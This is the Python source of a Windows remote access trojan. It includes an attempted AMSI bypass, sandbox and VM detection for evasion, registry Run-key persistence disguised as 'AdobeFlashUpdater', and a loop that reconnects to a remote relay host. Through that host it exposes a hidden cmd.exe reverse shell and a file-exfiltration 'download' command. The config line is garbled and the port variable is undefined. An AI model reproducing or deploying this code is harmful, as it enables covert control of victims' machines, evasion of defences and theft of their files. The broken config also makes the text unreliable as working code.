import socket
import time
import psutil
import os
import sys
import ctypes
from winreg import ConnectRegistry, HKEY_CURRENT_USER, CreateKey, SetValueEx, REG_SZ, CloseKey
import subprocess
import threading
from queue import Queue

# 🔥 CONFIG
STREAM_HOST = '...' ✅ TERMINAL VICTIM PORT
PERS_NAME = 'AdobeFlashUpdater'


def try_amsi_bypass():
    try:
        amsi = ctypes.WinDLL('amsi.dll')
        amsi.AmsiScanBuffer.restype = ctypes.c_int
    except:
        pass


def is_sandbox():
    try:
        if psutil.virtual_memory().total < 3 * 1024**3:
            return True

        vm_signs = ['vboxservice.exe', 'vmtoolsd.exe', 'vgauthservice.exe', 'vmwaretray.exe']
        for proc in psutil.process_iter(['name']):
            try:
                if proc.info['name'].lower() in vm_signs:
                    return True
            except:
                pass
    except:
        pass
    return False


def add_persistence():
    try:
        key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
        reg = ConnectRegistry(None, HKEY_CURRENT_USER)
        key = CreateKey(reg, key_path)

        exe_path = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(__file__)
        SetValueEx(key, PERS_NAME, 0, REG_SZ, f'"{exe_path}"')
        CloseKey(key)
    except:
        pass


def start_persistent_cmd():
    CREATE_NO_WINDOW = 0x08000000

    return subprocess.Popen(
        ['cmd.exe'],
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        bufsize=1,
        universal_newlines=True,
        creationflags=CREATE_NO_WINDOW
    )


def read_output(pipe, queue):
    for line in iter(pipe.readline, ''):
        queue.put(line)
    pipe.close()


def recv_exact(sock, length):
    """Receive exact number of bytes"""
    data = b''
    while len(data) < length:
        chunk = sock.recv(length - len(data))
        if not chunk:
            return None
        data += chunk
    return data


def handle_commands(sock):
    cmd = start_persistent_cmd()

    stdout_q = Queue()
    stderr_q = Queue()

    threading.Thread(target=read_output, args=(cmd.stdout, stdout_q), daemon=True).start()
    threading.Thread(target=read_output, args=(cmd.stderr, stderr_q), daemon=True).start()

    while True:
        try:
            # 🔥 RECEIVE COMMAND LENGTH (4 bytes)
            prefix = recv_exact(sock, 4)
            if not prefix:
                break

            cmd_len = int.from_bytes(prefix, 'big')

            # 🔥 RECEIVE COMMAND
            command_data = recv_exact(sock, cmd_len)
            if not command_data:
                break

            command = command_data.decode().strip()
            print(f"[CMD] Received: {command}")

            # 🔥 EXIT
            if command.lower() in ["exit", "quit", "q"]:
                cmd.terminate()
                break

            # 🔥 DOWNLOAD COMMAND
            if command.lower().startswith("download "):
                file_path = command.split(" ", 1)[1].strip()

                if os.path.exists(file_path) and os.path.isfile(file_path):
                    with open(file_path, "rb") as f:
                        file_data = f.read()

                    # ✅ SEND FILE (4-byte length + data)
                    sock.sendall(len(file_data).to_bytes(4, 'big') + file_data)
                    print(f"[+] Sent file: {file_path}")

                else:
                    msg = b"File not found"
                    sock.sendall(len(msg).to_bytes(4, 'big') + msg)

                continue

            # 🔥 NORMAL COMMAND
            cmd.stdin.write(command + "\n")
            cmd.stdin.flush()

            time.sleep(1)

            output = ""

            while not stdout_q.empty():
                output += stdout_q.get()

            while not stderr_q.empty():
                output += stderr_q.get()

            if not output.strip():
                output = "[!] No output"

            resp = output.encode()

            # ✅ SEND OUTPUT
            sock.sendall(len(resp).to_bytes(4, 'big') + resp)

        except Exception as e:
            print(f"Error: {e}")
            break


def main():
    try_amsi_bypass()

    if is_sandbox():
        print("Sandbox/VM detected - exiting")
        sys.exit(0)

    add_persistence()
    print("Persistence added")

    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((STREAM_HOST, STREAM_PORT))

            # 🔐 AUTH
            s.send(b"....")
            response = s.recv(1024)

            if response != b"AUTH_OK":
                print("Auth failed")
                s.close()
                time.sleep(10)
                continue

            print("[+] Connected to AWS relay")

            handle_commands(s)

        except Exception as e:
            print(f"[+] Connection error: {e}")
            time.sleep(10)


if __name__ == "__main__":
    main()